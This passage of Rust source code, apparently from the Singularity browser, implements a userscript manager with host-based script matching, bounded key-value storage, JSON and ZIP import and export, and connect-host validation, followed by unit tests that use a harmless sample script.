        if let Some(pos) = self.entries.iter().position(|(k, _)| k == id) {
            if let Some((_, old)) = self.entries.remove(pos) {
                self.total_bytes = self.total_bytes.saturating_sub(old.len());
            }
        }
        let len = source.len();
        if len > MAX_SOURCE_LRU_BYTES {
            return;
        }
        while self.entries.len() >= MAX_SOURCE_LRU_ENTRIES
            || self.total_bytes.saturating_add(len) > MAX_SOURCE_LRU_BYTES
        {
            let Some((_, evicted)) = self.entries.pop_front() else {
                break;
            };
            self.total_bytes = self.total_bytes.saturating_sub(evicted.len());
        }
        self.total_bytes = self.total_bytes.saturating_add(len);
        self.entries.push_back((id.to_string(), source));
    }

    fn remove(&mut self, id: &str) {
        if let Some(pos) = self.entries.iter().position(|(k, _)| k == id) {
            if let Some((_, old)) = self.entries.remove(pos) {
                self.total_bytes = self.total_bytes.saturating_sub(old.len());
            }
        }
    }
}

#[derive(Debug, Clone, Default)]
struct HostScriptIndex {
    exact_hosts: HashMap<String, Vec<String>>,
    suffix_hosts: HashMap<String, Vec<String>>,
    wildcard_ids: Vec<String>,
}

impl HostScriptIndex {
    fn rebuild(scripts: &BTreeMap<String, UserScriptRecord>) -> Self {
        let mut idx = Self::default();
        for rec in scripts.values() {
            if !rec.enabled {
                continue;
            }
            let mut is_wildcard = !rec.meta.includes.is_empty();
            for pat in &rec.meta.matches {
                let p = pat.trim();
                if p == "<all_urls>" {
                    is_wildcard = true;
                    continue;
                }
                let Some(sep) = p.find("://") else {
                    is_wildcard = true;
                    continue;
                };
                let scheme = &p[..sep];
                if scheme.eq_ignore_ascii_case("file") {
                    continue;
                }
                let rest = &p[sep + 3..];
                let Some(slash_idx) = rest.find('/') else {
                    is_wildcard = true;
                    continue;
                };
                let Some(p_host) = extract_bracketed_or_plain_host(&rest[..slash_idx], true) else {
                    is_wildcard = true;
                    continue;
                };
                if p_host == "*" {
                    is_wildcard = true;
                } else if let Some(base) = p_host.strip_prefix("*.") {
                    if base.is_empty() {
                        is_wildcard = true;
                    } else {
                        let key = base.to_ascii_lowercase();
                        let bucket = idx.suffix_hosts.entry(key).or_default();
                        if bucket.last().map(String::as_str) != Some(rec.id.as_str()) {
                            bucket.push(rec.id.clone());
                        }
                    }
                } else {
                    let key = p_host.to_ascii_lowercase();
                    let bucket = idx.exact_hosts.entry(key).or_default();
                    if bucket.last().map(String::as_str) != Some(rec.id.as_str()) {
                        bucket.push(rec.id.clone());
                    }
                }
            }
            if is_wildcard {
                idx.wildcard_ids.push(rec.id.clone());
            }
        }
        idx
    }

    fn collect_candidates<'a>(&'a self, host_lower: &str, out: &mut BTreeSet<&'a str>) {
        if let Some(ids) = self.exact_hosts.get(host_lower) {
            for id in ids {
                out.insert(id.as_str());
            }
        }
        if let Some(ids) = self.suffix_hosts.get(host_lower) {
            for id in ids {
                out.insert(id.as_str());
            }
        }
        let mut cursor = host_lower;
        while let Some(dot) = cursor.find('.') {
            let parent = &cursor[dot + 1..];
            if parent.is_empty() {
                break;
            }
            if let Some(ids) = self.suffix_hosts.get(parent) {
                for id in ids {
                    out.insert(id.as_str());
                }
            }
            cursor = parent;
        }
        for id in &self.wildcard_ids {
            out.insert(id.as_str());
        }
    }
}

/// Manages installed userscripts under `<root>/userscripts/`.
#[derive(Debug)]
pub struct UserscriptManager {
    root_dir: PathBuf,
    scripts: BTreeMap<String, UserScriptRecord>,
    host_index: HostScriptIndex,
    source_cache: Mutex<SourceLruCache>,
    index_dirty: bool,
    last_kv_save: Option<std::time::Instant>,
}

impl Clone for UserscriptManager {
    fn clone(&self) -> Self {
        Self {
            root_dir: self.root_dir.clone(),
            scripts: self.scripts.clone(),
            host_index: self.host_index.clone(),
            source_cache: Mutex::new(SourceLruCache::default()),
            index_dirty: self.index_dirty,
            last_kv_save: self.last_kv_save,
        }
    }
}

impl Drop for UserscriptManager {
    fn drop(&mut self) {
        if self.index_dirty {
            let _ = self.flush_index();
        }
    }
}

fn kv_total_bytes(kv: &BTreeMap<String, String>) -> usize {
    kv.iter()
        .fold(0usize, |acc, (k, v)| acc.saturating_add(k.len()).saturating_add(v.len()))
}

fn insert_kv_bounded(
    kv: &mut BTreeMap<String, String>,
    key: &str,
    value: String,
) -> Result<(), String> {
    let cur_bytes = kv_total_bytes(kv);
    let (next_keys, next_bytes) = if let Some(prev) = kv.get(key) {
        let adjusted = cur_bytes
            .saturating_sub(prev.len())
            .saturating_add(value.len());
        (kv.len(), adjusted)
    } else {
        let added = key.len().saturating_add(value.len());
        (kv.len().saturating_add(1), cur_bytes.saturating_add(added))
    };
    if next_keys > MAX_KV_KEYS_PER_SCRIPT {
        return Err(format!(
            "Userscript KV storage key limit exceeded (max {MAX_KV_KEYS_PER_SCRIPT})"
        ));
    }
    if next_bytes > MAX_KV_TOTAL_BYTES_PER_SCRIPT {
        return Err(format!(
            "Userscript KV storage byte limit exceeded (max {MAX_KV_TOTAL_BYTES_PER_SCRIPT} bytes)"
        ));
    }
    kv.insert(key.to_string(), value);
    Ok(())
}

fn is_valid_userscript_id(id: &str) -> bool {
    id.len() == 32 && id.bytes().all(|b| b.is_ascii_hexdigit())
}

impl UserscriptManager {
    /// Opens or initializes `<root>/userscripts/` and loads all persisted scripts.
    pub fn open_at(root: &Path) -> Result<Self, String> {
        let dir = root.join("userscripts");
        fs::create_dir_all(&dir)
            .map_err(|e| format!("Failed to create userscripts directory: {}", e))?;
        let mut mgr = Self {
            root_dir: dir,
            scripts: BTreeMap::new(),
            host_index: HostScriptIndex::default(),
            source_cache: Mutex::new(SourceLruCache::default()),
            index_dirty: false,
            last_kv_save: None,
        };
        let index_path = mgr.root_dir.join("index.json");
        if index_path.is_file() {
            let raw = fs::read_to_string(&index_path)
                .map_err(|e| format!("Failed to read userscripts index: {}", e))?;
            let entries: Vec<UserscriptIndexEntry> = serde_json::from_str(&raw)
                .map_err(|e| format!("Corrupt userscripts index.json: {}", e))?;
            for entry in entries {
                if !is_valid_userscript_id(&entry.id) {
                    continue;
                }
                let src_path = mgr.root_dir.join(format!("{}.user.js", entry.id));
                let meta_ok = fs::metadata(&src_path).is_ok_and(|m| m.is_file() && m.len() > 0);
                if !meta_ok {
                    continue;
                }
                mgr.scripts.insert(
                    entry.id.clone(),
                    UserScriptRecord {
                        id: entry.id,
                        meta: entry.meta,
                        source: String::new(),
                        enabled: entry.enabled,
                        kv_storage: entry.kv_storage,
                        granted_connect_hosts: entry.granted_connect_hosts,
                        installed_unix: entry.installed_unix,
                        updated_unix: entry.updated_unix,
                    },
                );
            }
        }
        mgr.rebuild_host_index();
        Ok(mgr)
    }

    fn rebuild_host_index(&mut self) {
        self.host_index = HostScriptIndex::rebuild(&self.scripts);
    }

    /// Lazily loads a userscript's `.user.js` source body using a bounded `Arc<str>` LRU cache.
    pub fn load_source(&self, id: &str) -> Option<Arc<str>> {
        if !is_valid_userscript_id(id) {
            return None;
        }
        let rec = self.scripts.get(id)?;
        if let Ok(mut cache) = self.source_cache.lock() {
            if let Some(hit) = cache.get(id) {
                return Some(hit);
            }
        }
        let arc_src: Arc<str> = if !rec.source.is_empty() {
            Arc::from(rec.source.as_str())
        } else {
            let src_path = self.root_dir.join(format!("{}.user.js", id));
            let disk_src = fs::read_to_string(&src_path).ok()?;
            if disk_src.is_empty() {
                return None;
            }
            Arc::from(disk_src)
        };
        if let Ok(mut cache) = self.source_cache.lock() {
            cache.insert(id, Arc::clone(&arc_src));
        }
        Some(arc_src)
    }

    pub fn storage_dir(&self) -> &Path {
        &self.root_dir
    }

    fn upsert_parsed_in_memory(&mut self, id: &str, meta: UserScriptMeta, source: &str) {
        let now = unix_now();
        if let Some(prev) = self.scripts.get_mut(id) {
            prev.meta = meta;
            prev.source.clear();
            prev.source.push_str(source);
            prev.updated_unix = now;
        } else {
            self.scripts.insert(
                id.to_string(),
                UserScriptRecord {
                    id: id.to_string(),
                    meta,
                    source: source.to_string(),
                    enabled: true,
                    kv_storage: BTreeMap::new(),
                    granted_connect_hosts: Vec::new(),
                    installed_unix: now,
                    updated_unix: now,
                },
            );
        }
        if let Ok(mut cache) = self.source_cache.lock() {
            cache.insert(id, Arc::from(source));
        }
        self.rebuild_host_index();
    }

    /// Inserts or updates a parsed userscript in memory (preserving local enabled/KV/connect state on update)
    /// without performing any disk I/O.
    fn upsert_script_in_memory(&mut self, source: &str) -> Result<String, String> {
        let meta = parse_userscript_metadata(source)?;
        let id = meta.compute_id();
        if !is_valid_userscript_id(&id) {
            return Err(format!("Invalid userscript id '{}'", id));
        }
        self.upsert_parsed_in_memory(&id, meta, source);
        Ok(id)
    }

    /// Installs or updates a userscript from source text, preserving existing KV storage on update.
    pub fn install_source(&mut self, source: &str) -> Result<UserScriptRecord, String> {
        let meta = parse_userscript_metadata(source)?;
        let id = meta.compute_id();
        self.write_script_source(&id, source)?;
        self.upsert_parsed_in_memory(&id, meta, source);
        self.save_index()?;
        self.scripts
            .get(&id)
            .cloned()
            .ok_or_else(|| format!("Userscript '{}' missing after install", id))
    }

    pub fn remove(&mut self, id: &str) -> Result<bool, String> {
        if !is_valid_userscript_id(id) {
            return Err(format!("Invalid userscript id '{}'", id));
        }
        let existed = self.scripts.remove(id).is_some();
        if existed {
            if let Ok(mut cache) = self.source_cache.lock() {
                cache.remove(id);
            }
            self.rebuild_host_index();
            let _ = fs::remove_file(self.root_dir.join(format!("{}.user.js", id)));
            self.save_index()?;
        }
        Ok(existed)
    }

    pub fn set_enabled(&mut self, id: &str, enabled: bool) -> Result<(), String> {
        let rec = self
            .scripts
            .get_mut(id)
            .ok_or_else(|| format!("Userscript '{}' not found", id))?;
        rec.enabled = enabled;
        rec.updated_unix = unix_now();
        if !enabled {
            if let Ok(mut cache) = self.source_cache.lock() {
                cache.remove(id);
            }
        }
        self.rebuild_host_index();
        self.save_index()
    }

    pub fn grant_connect_host(&mut self, id: &str, host: &str) -> Result<(), String> {
        let clean = validate_connect_host(host)?;
        let rec = self
            .scripts
            .get_mut(id)
            .ok_or_else(|| format!("Userscript '{}' not found", id))?;
        if !rec.granted_connect_hosts.iter().any(|h| h == &clean) {
            rec.granted_connect_hosts.push(clean);
            self.save_index()?;
        }
        Ok(())
    }

    /// Persistent `GM_getValue` backend.
    pub fn kv_get(&self, script_id: &str, key: &str) -> Option<&str> {
        self.scripts
            .get(script_id)
            .and_then(|s| s.kv_storage.get(key))
            .map(|s| s.as_str())
    }

    /// Persistent `GM_setValue` backend (bounded to 512 keys / 4 MiB per script).
    pub fn kv_set(&mut self, script_id: &str, key: &str, value: String) -> Result<(), String> {
        let rec = self
            .scripts
            .get_mut(script_id)
            .ok_or_else(|| format!("Userscript '{}' not found", script_id))?;
        insert_kv_bounded(&mut rec.kv_storage, key, value)?;
        self.maybe_save_index()
    }

    /// Persistent `GM_deleteValue` backend.
    pub fn kv_delete(&mut self, script_id: &str, key: &str) -> Result<bool, String> {
        let rec = self
            .scripts
            .get_mut(script_id)
            .ok_or_else(|| format!("Userscript '{}' not found", script_id))?;
        let removed = rec.kv_storage.remove(key).is_some();
        if removed {
            self.maybe_save_index()?;
        }
        Ok(removed)
    }

    /// Flushes any pending debounced `index.json` updates to disk immediately.
    pub fn flush_index(&mut self) -> Result<(), String> {
        if self.index_dirty {
            self.save_index()?;
            self.last_kv_save = Some(std::time::Instant::now());
        }
        Ok(())
    }

    /// Persistent `GM_listValues` backend.
    pub fn kv_list(&self, script_id: &str) -> Vec<String> {
        self.scripts
            .get(script_id)
            .map(|s| s.kv_storage.keys().cloned().collect())
            .unwrap_or_default()
    }

    pub fn get(&self, id: &str) -> Option<&UserScriptRecord> {
        self.scripts.get(id)
    }

    pub fn list(&self) -> Vec<&UserScriptRecord> {
        self.scripts.values().collect()
    }

    /// Returns all enabled userscripts matching `(url, is_main_frame, run_at)` using O(1) host bucket lookup.
    pub fn scripts_for_url(
        &self,
        url: &str,
        is_main_frame: bool,
        run_at: Option<RunAt>,
    ) -> Vec<&UserScriptRecord> {
        let Some(prepared) = PreparedWebUrl::parse(url) else {
            return Vec::new();
        };
        let host_lower = if prepared.parts.host.bytes().any(|b| b.is_ascii_uppercase()) {
            Cow::Owned(prepared.parts.host.to_ascii_lowercase())
        } else {
            Cow::Borrowed(prepared.parts.host)
        };
        let mut candidates: BTreeSet<&str> = BTreeSet::new();
        self.host_index
            .collect_candidates(host_lower.as_ref(), &mut candidates);
        candidates
            .into_iter()
            .filter_map(|id| self.scripts.get(id))
            .filter(|rec| {
                rec.enabled
                    && run_at.is_none_or(|r| rec.meta.run_at == r)
                    && prepared.matches_meta(&rec.meta, is_main_frame)
            })
            .collect()
    }

    /// Exports all installed scripts + KV storage as portable JSON (lazily hydrating `.user.js` bodies).
    pub fn export_json(&self) -> Result<String, String> {
        let mut owned = Vec::with_capacity(self.scripts.len());
        for rec in self.scripts.values() {
            let mut copy = rec.clone();
            if copy.source.is_empty() {
                if let Some(src) = self.load_source(&rec.id) {
                    copy.source = src.to_string();
                }
            }
            owned.push(copy);
        }
        let bundle = UserscriptExportBundleRefOwned {
            format: "singularity-userscripts-v1",
            exported_unix: unix_now(),
            scripts: owned,
        };
        serde_json::to_string_pretty(&bundle)
            .map_err(|e| format!("Failed to serialize userscripts JSON: {}", e))
    }

    /// Imports scripts from Singularity JSON or Tampermonkey/Violentmonkey JSON export.
    /// Validates and parses all incoming entries before mutating state or writing files on disk.
    pub fn import_json(&mut self, raw_json: &str) -> Result<usize, String> {
        let staged: Vec<StagedUserscriptImport> = if let Ok(bundle) =
            serde_json::from_str::<UserscriptExportBundle>(raw_json)
        {
            if !bundle.format.is_empty() {
                let mut items = Vec::with_capacity(bundle.scripts.len());
                for rec in bundle.scripts {
                    let meta = parse_userscript_metadata(&rec.source)?;
                    let id = meta.compute_id();
                    if !is_valid_userscript_id(&id) {
                        return Err(format!("Invalid userscript id '{}'", id));
                    }
                    items.push(StagedUserscriptImport {
                        id,
                        meta,
                        source: rec.source,
                        enabled: Some(rec.enabled),
                        kv: rec.kv_storage.into_iter().collect(),
                    });
                }
                items
            } else {
                stage_generic_json_scripts(raw_json)?
            }
        } else {
            stage_generic_json_scripts(raw_json)?
        };
        self.commit_staged_imports(staged)
    }

    fn commit_staged_imports(
        &mut self,
        staged: Vec<StagedUserscriptImport>,
    ) -> Result<usize, String> {
        let count = staged.len();
        if count == 0 {
            return Ok(0);
        }
        let prev_scripts = self.scripts.clone();
        let mut created_files: Vec<PathBuf> = Vec::new();
        for item in &staged {
            let existed = prev_scripts.contains_key(&item.id);
            let src_path = self.root_dir.join(format!("{}.user.js", item.id));
            let file_existed = src_path.is_file();
            if let Err(err) = self.write_script_source(&item.id, &item.source) {
                for path in created_files {
                    let _ = fs::remove_file(path);
                }
                return Err(err);
            }
            if !existed && !file_existed {
                created_files.push(src_path);
            }
        }

        let now = unix_now();
        let mut cache_updates: Vec<(String, String)> = Vec::with_capacity(count);
        for item in staged {
            let id = item.id;
            if let Some(prev) = self.scripts.get_mut(&id) {
                prev.meta = item.meta;
                prev.source = item.source.clone();
                prev.updated_unix = now;
            } else {
                self.scripts.insert(
                    id.clone(),
                    UserScriptRecord {
                        id: id.clone(),
                        meta: item.meta,
                        source: item.source.clone(),
                        enabled: true,
                        kv_storage: BTreeMap::new(),
                        granted_connect_hosts: Vec::new(),
                        installed_unix: now,
                        updated_unix: now,
                    },
                );
            }
            // Never trust `granted_connect_hosts` from an imported archive; only hosts
            // granted locally on this device are preserved.
            if let Some(entry) = self.scripts.get_mut(&id) {
                if let Some(en) = item.enabled {
                    entry.enabled = en;
                }
                for (k, v) in item.kv {
                    if insert_kv_bounded(&mut entry.kv_storage, &k, v).is_err() {
                        break;
                    }
                }
            }
            cache_updates.push((id, item.source));
        }

        if let Err(err) = self.save_index() {
            self.scripts = prev_scripts;
            self.rebuild_host_index();
            for path in created_files {
                let _ = fs::remove_file(path);
            }
            return Err(err);
        }

        if let Ok(mut cache) = self.source_cache.lock() {
            for (id, src) in cache_updates {
                cache.insert(&id, Arc::from(src));
            }
        }
        self.rebuild_host_index();
        Ok(count)
    }

    /// Exports a Tampermonkey/Violentmonkey-compatible ZIP archive containing `<slug>-<id12>.user.js`,
    /// `<slug>-<id12>.storage.json`, `<slug>-<id12>.options.json`, plus `singularity-userscripts.json`.
    pub fn export_zip(&self) -> Result<Vec<u8>, String> {
        let mut buf = Vec::new();
        {
            let mut zw = zip::ZipWriter::new(Cursor::new(&mut buf));
            let opts = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Deflated);
            let mut write_entry = |name: String, data: &[u8]| -> Result<(), String> {
                zw.start_file(name, opts).map_err(|e| e.to_string())?;
                zw.write_all(data).map_err(|e| e.to_string())
            };

            for rec in self.scripts.values() {
                let stem = sanitize_filename_stem(&rec.meta.name, &rec.id);
                let src_arc = self.load_source(&rec.id);
                let src_bytes = src_arc
                    .as_deref()
                    .unwrap_or(rec.source.as_str())
                    .as_bytes();
                write_entry(format!("{}.user.js", stem), src_bytes)?;

                // Encode stored JSON values natively so `import_zip` (`v.to_string()`) preserves
                // exact types (e.g. string "true" vs boolean true, number 42 vs string "42").
                let mut typed_storage = serde_json::Map::with_capacity(rec.kv_storage.len());
                for (k, raw_v) in &rec.kv_storage {
                    let json_v = serde_json::from_str::<serde_json::Value>(raw_v)
                        .unwrap_or_else(|_| serde_json::Value::String(raw_v.clone()));
                    typed_storage.insert(k.clone(), json_v);
                }
                let storage_payload = serde_json::json!({ "data": typed_storage }).to_string();
                write_entry(format!("{}.storage.json", stem), storage_payload.as_bytes())?;

                let options_payload = serde_json::json!({
                    "enabled": rec.enabled,
                    "granted_connect_hosts": rec.granted_connect_hosts
                })
                .to_string();
                write_entry(format!("{}.options.json", stem), options_payload.as_bytes())?;
            }

            let manifest_json = self.export_json()?;
            write_entry("singularity-userscripts.json".into(), manifest_json.as_bytes())?;
            zw.finish().map_err(|e| e.to_string())?;
        }
        Ok(buf)
    }

    /// Imports a Singularity, Tampermonkey, or Violentmonkey `.zip` backup archive.
    pub fn import_zip(&mut self, zip_bytes: &[u8]) -> Result<usize, String> {
        let mut archive = zip::ZipArchive::new(Cursor::new(zip_bytes))
            .map_err(|e| format!("Invalid ZIP archive: {}", e))?;

        if archive.len() > MAX_ZIP_IMPORT_ENTRIES {
            return Err(format!(
                "ZIP archive exceeds maximum entry limit ({})",
                MAX_ZIP_IMPORT_ENTRIES
            ));
        }

        let mut user_js_files: BTreeMap<String, String> = BTreeMap::new();
        let mut storage_files: BTreeMap<String, Vec<(String, String)>> = BTreeMap::new();
        let mut options_enabled: BTreeMap<String, bool> = BTreeMap::new();
        let mut native_manifest: Option<String> = None;
        let mut total_decompressed: usize = 0;

        for i in 0..archive.len() {
            let file = archive.by_index(i).map_err(|e| e.to_string())?;
            if file.is_dir() {
                continue;
            }
            let name = file.name().to_string();
            let remaining_budget = MAX_ZIP_IMPORT_TOTAL_BYTES.saturating_sub(total_decompressed);
            let per_entry_limit = MAX_USERSCRIPT_BYTES.min(remaining_budget);
            let mut raw_buf = Vec::new();
            if file
                .take((per_entry_limit as u64).saturating_add(1))
                .read_to_end(&mut raw_buf)
                .is_err()
            {
                continue;
            }
            if raw_buf.len() > MAX_USERSCRIPT_BYTES {
                return Err(format!(
                    "ZIP entry '{}' exceeds maximum userscript size ({} bytes)",
                    name, MAX_USERSCRIPT_BYTES
                ));
            }
            if total_decompressed.saturating_add(raw_buf.len()) > MAX_ZIP_IMPORT_TOTAL_BYTES {
                return Err(format!(
                    "ZIP archive exceeds cumulative decompressed size limit ({} bytes)",
                    MAX_ZIP_IMPORT_TOTAL_BYTES
                ));
            }
            total_decompressed += raw_buf.len();
            let Ok(text) = String::from_utf8(raw_buf) else {
                continue;
            };

            if name == "singularity-userscripts.json" {
                native_manifest = Some(text);
                continue;
            }
            if let Some(stem) = name.strip_suffix(".user.js") {
                user_js_files.insert(stem.to_string(), text);
            } else if let Some(stem) = name.strip_suffix(".storage.json") {
                if let Ok(val) = serde_json::from_str::<serde_json::Value>(&text) {
                    if let Some(obj) = val.get("data").and_then(|d| d.as_object()) {
                        let kv: Vec<(String, String)> = obj
                            .iter()
                            .map(|(k, v)| (k.clone(), v.to_string()))
                            .collect();
                        storage_files.insert(stem.to_string(), kv);
                    }
                }
            } else if let Some(stem) = name.strip_suffix(".options.json") {
                if let Ok(val) = serde_json::from_str::<serde_json::Value>(&text) {
                    if let Some(en) = val.get("enabled").and_then(|b| b.as_bool()) {
                        options_enabled.insert(stem.to_string(), en);
                    }
                }
            }
        }

        if let Some(manifest) = native_manifest {
            return self.import_json(&manifest);
        }

        let mut staged = Vec::with_capacity(user_js_files.len());
        for (stem, src) in user_js_files {
            let meta = parse_userscript_metadata(&src)?;
            let id = meta.compute_id();
            if !is_valid_userscript_id(&id) {
                return Err(format!("Invalid userscript id '{}'", id));
            }
            staged.push(StagedUserscriptImport {
                id,
                meta,
                source: src,
                enabled: options_enabled.remove(&stem),
                kv: storage_files.remove(&stem).unwrap_or_default(),
            });
        }
        self.commit_staged_imports(staged)
    }

    fn write_script_source(&self, id: &str, source: &str) -> Result<(), String> {
        if !is_valid_userscript_id(id) {
            return Err(format!("Invalid userscript id '{}'", id));
        }
        let src_path = self.root_dir.join(format!("{}.user.js", id));
        atomic_write_file(&src_path, source.as_bytes())
    }

    fn maybe_save_index(&mut self) -> Result<(), String> {
        self.index_dirty = true;
        let should_write = self
            .last_kv_save
            .is_none_or(|t| t.elapsed() >= INDEX_SAVE_DEBOUNCE);
        if should_write {
            self.save_index()?;
            self.last_kv_save = Some(std::time::Instant::now());
        }
        Ok(())
    }

    fn save_index(&mut self) -> Result<(), String> {
        let mut index = Vec::with_capacity(self.scripts.len());
        for rec in self.scripts.values() {
            if !is_valid_userscript_id(&rec.id) {
                return Err(format!("Invalid userscript id '{}'", rec.id));
            }
            index.push(UserscriptIndexEntryRef {
                id: &rec.id,
                meta: &rec.meta,
                enabled: rec.enabled,
                kv_storage: &rec.kv_storage,
                granted_connect_hosts: &rec.granted_connect_hosts,
                installed_unix: rec.installed_unix,
                updated_unix: rec.updated_unix,
            });
        }
        let json = serde_json::to_string_pretty(&index)
            .map_err(|e| format!("Failed to serialize userscripts index: {}", e))?;
        atomic_write_file(&self.root_dir.join("index.json"), json.as_bytes())?;
        self.index_dirty = false;
        Ok(())
    }
}

struct StagedUserscriptImport {
    id: String,
    meta: UserScriptMeta,
    source: String,
    enabled: Option<bool>,
    kv: Vec<(String, String)>,
}

fn stage_generic_json_scripts(raw_json: &str) -> Result<Vec<StagedUserscriptImport>, String> {
    let val: serde_json::Value =
        serde_json::from_str(raw_json).map_err(|e| format!("Invalid JSON backup: {}", e))?;
    let arr = val
        .get("scripts")
        .and_then(|v| v.as_array())
        .ok_or_else(|| "Unrecognized userscript JSON backup format".to_string())?;
    let mut staged = Vec::with_capacity(arr.len());
    for item in arr {
        let src = item
            .get("source")
            .or_else(|| item.get("code"))
            .and_then(|v| v.as_str());
        if let Some(code) = src {
            let meta = parse_userscript_metadata(code)?;
            let id = meta.compute_id();
            if !is_valid_userscript_id(&id) {
                return Err(format!("Invalid userscript id '{}'", id));
            }
            let kv = item
                .get("storage")
                .and_then(|s| s.get("data"))
                .and_then(|d| d.as_object())
                .map(|obj| obj.iter().map(|(k, v)| (k.clone(), v.to_string())).collect())
                .unwrap_or_default();
            staged.push(StagedUserscriptImport {
                id,
                meta,
                source: code.to_string(),
                enabled: None,
                kv,
            });
        }
    }
    Ok(staged)
}

fn validate_connect_host(host: &str) -> Result<String, String> {
    let clean = host.trim().to_ascii_lowercase();
    if clean.is_empty() {
        return Err("Connect host cannot be empty".into());
    }
    if clean.len() > 253 {
        return Err("Connect host exceeds maximum DNS length".into());
    }
    if clean
        .chars()
        .any(|c| c.is_whitespace() || c.is_control() || matches!(c, '*' | '?' | '@' | '/' | '\\' | ':' | '#' | '[' | ']' | '%'))
    {
        return Err(format!(
            "Connect host '{}' must be a bare DNS hostname (no wildcards, schemes, paths, ports, or whitespace)",
            host
        ));
    }
    if clean.starts_with('.') || clean.ends_with('.') || !clean.contains('.') {
        return Err(format!(
            "Connect host '{}' must be a valid fully qualified domain name",
            host
        ));
    }
    if is_loopback_or_local_host(&clean) || crate::parse_flexible_ipv4(&clean).is_some() {
        return Err(format!(
            "Connect host '{}' cannot be a loopback, local, private, or IP literal address",
            host
        ));
    }
    for label in clean.split('.') {
        if label.is_empty()
            || label.len() > 63
            || label.starts_with('-')
            || label.ends_with('-')
            || !label.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
        {
            return Err(format!(
                "Connect host '{}' contains an invalid DNS label",
                host
            ));
        }
    }
    Ok(clean)
}

fn sanitize_filename_stem(name: &str, id: &str) -> String {
    let cleaned: String = name
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
                c
            } else {
                '_'
            }
        })
        .take(40)
        .collect();
    let trimmed = cleaned.trim_matches('_');
    let id_suffix = &id[..id.len().min(12)];
    if trimmed.is_empty() {
        id.to_string()
    } else if id_suffix.is_empty() {
        trimmed.to_string()
    } else {
        format!("{trimmed}-{id_suffix}")
    }
}

fn atomic_write_file(path: &Path, bytes: &[u8]) -> Result<(), String> {
    crate::atomic_write_file(path, bytes, "us").map_err(|e| e.to_string())
}

// ============================================================================
// Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;

    const SAMPLE_SCRIPT: &str = r#"// ==UserScript==
// @name         Singularity Enhancer
// @name:fr      Améliorateur Singularity
// @namespace    https://singularity.browser/scripts
// @version      1.4.2
// @description  Clean OLED tweaks
// @description:fr Améliorations OLED propres
// @author       Singularity Team
// @icon         https://example.com/icon.png
// @match        *://*.example.com/*
// @include      https://docs.rs/*
// @exclude      *://admin.example.com/*
// @exclude-match https://billing.example.com/*
// @grant        GM_getValue
// @grant        GM_setValue
// @grant        GM_addStyle
// @grant        GM_xmlhttpRequest
// @grant        unsafeWindow
// @require      https://cdn.example.com/lib.js#sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
// @resource     themeCss https://cdn.example.com/oled.css
// @run-at       document-start
// @connect      api.example.com
// @noframes
// @updateURL    https://example.com/enhancer.meta.js
// @downloadURL  https://example.com/enhancer.user.js
// @homepageURL  https://example.com/enhancer
// ==/UserScript==

GM_addStyle("body { background: #000 !important; }");
"#;

    #[test]
    fn test_parse_userscript_metadata_and_localization() {
        let meta = parse_userscript_metadata(SAMPLE_SCRIPT).expect("parse metadata");
        assert_eq!(meta.name, "Singularity Enhancer");
        assert_eq!(meta.display_name("fr"), "Améliorateur Singularity");
        assert_eq!(meta.display_name("fr-FR"), "Améliorateur Singularity");
        assert_eq!(meta.display_name("de"), "Singularity Enhancer");
        assert_eq!(meta.version.as_deref(), Some("1.4.2"));
        assert_eq!(meta.author.as_deref(), Some("Singularity Team"));
        assert_eq!(meta.run_at, RunAt::DocumentStart);
        assert!(meta.noframes);
        assert_eq!(meta.resources.get("themeCss").map(String::as_str), Some("https://cdn.example.com/oled.css"));
        assert_eq!(meta.connects, vec!["api.example.com"]);
        assert_eq!(meta.update_url.as_deref(), Some("https://example.com/enhancer.meta.js"));
        assert_eq!(meta.download_url.as_deref(), Some("https://example.com/enhancer.user.js"));
        assert_eq!(meta.homepage_url.as_deref(), Some("https://example.com/enhancer"));
    }

    #[test]
    fn test_url_matching_patterns_excludes_and_noframes() {
        let meta = parse_userscript_metadata(SAMPLE_SCRIPT).unwrap();

        assert!(matches_url(&meta, "https://example.com/home", true));
        assert!(matches_url(&meta, "http://sub.example.com/path?a=1", true));
        assert!(matches_url(&meta, "https://docs.rs/serde/latest", true));

        // @noframes blocks iframes
        assert!(!matches_url(&meta, "https://example.com/home", false));

        // @exclude and @exclude-match block matching URLs
        assert!(!matches_url(&meta, "https://admin.example.com/panel", true));
        assert!(!matches_url(&meta, "https://billing.example.com/pay", true));

        // Unrelated hosts and internal pages never match
        assert!(!matches_url(&meta, "https://evil-example.com/", true));
        assert!(!matches_url(&meta, "browser://settings", true));
    }

    #[test]
    fn test_sri_hash_verification_sha256_hex_and_base64() {
        let payload = b"console.log('singularity');";
        let sha_hex = hex::encode(Sha256::digest(payload));
        let sha_b64 = BASE64.encode(Sha256::digest(payload));

        assert!(verify_sri_hash(payload, &format!("https://cdn.test/a.js#sha256={}", sha_hex)).unwrap());
        assert!(verify_sri_hash(payload, &format!("#sha256={}", sha_b64)).unwrap());
        assert!(verify_sri_hash(payload, &format!("sha256-{}", sha_b64)).unwrap());

        // Tampered payload fails
        assert!(!verify_sri_hash(b"tampered", &format!("#sha256={}", sha_hex)).unwrap());
        // Missing SRI errors cleanly
        assert!(verify_sri_hash(payload, "https://cdn.test/a.js").is_err());
    }

    #[test]
    fn test_risk_analysis_and_isolated_wrapper_generation() {
        let meta = parse_userscript_metadata(SAMPLE_SCRIPT).unwrap();
        let risks = analyze_script_risks(&meta, SAMPLE_SCRIPT);
        assert!(risks.iter().any(|r| r.code == "gm_xhr"));
        assert!(risks.iter().any(|r| r.code == "unsafe_window"));
        // Has #sha256= on @require -> should NOT flag unverified_require
        assert!(!risks.iter().any(|r| r.code == "unverified_require"));

        let rec = UserScriptRecord {
            id: meta.compute_id(),
            meta,
            source: SAMPLE_SCRIPT.into(),
            enabled: true,
            kv_storage: BTreeMap::from([("theme".into(), "\"oled\"".into())]),
            granted_connect_hosts: vec!["api.example.com".into()],
            installed_unix: 100,
            updated_unix: 100,
        };
        let wrapped = generate_isolated_wrapper_js(&rec);
        assert!(wrapped.contains("GM_getValue"));
        assert!(wrapped.contains("GM_setValue"));
        assert!(wrapped.contains("GM_xmlhttpRequest"));
        assert!(wrapped.contains("GM_registerMenuCommand"));
        assert!(wrapped.contains("GM_notification"));
